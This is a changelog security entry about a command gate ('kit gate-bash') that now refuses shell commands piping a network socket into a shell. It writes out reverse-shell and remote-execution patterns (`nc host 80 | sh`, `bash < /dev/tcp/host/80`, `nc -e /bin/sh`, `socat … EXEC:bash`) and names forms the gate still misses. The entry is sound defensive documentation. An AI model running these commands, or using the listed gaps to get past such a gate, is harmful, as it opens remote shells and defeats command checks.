### Security

- **`kit gate-bash` refuses a network connection that a shell or interpreter runs as its program.**
  `curl … | bash` was refused and the same text over a raw socket passed: `nc host 80 | sh`,
  `openssl s_client … | sh`, `bash < /dev/tcp/host/80`, and tools that start the shell themselves
  (`nc -e /bin/sh`, `socat TCP:… EXEC:bash`). A port check (`nc -z`), a socket saved to a file and a
  plain port forward still pass. Not read: a shell joined to a socket through a named pipe, a file
  descriptor opened earlier, and what `ssh host` sends back (`src/install-gate-net-shell.ts`).
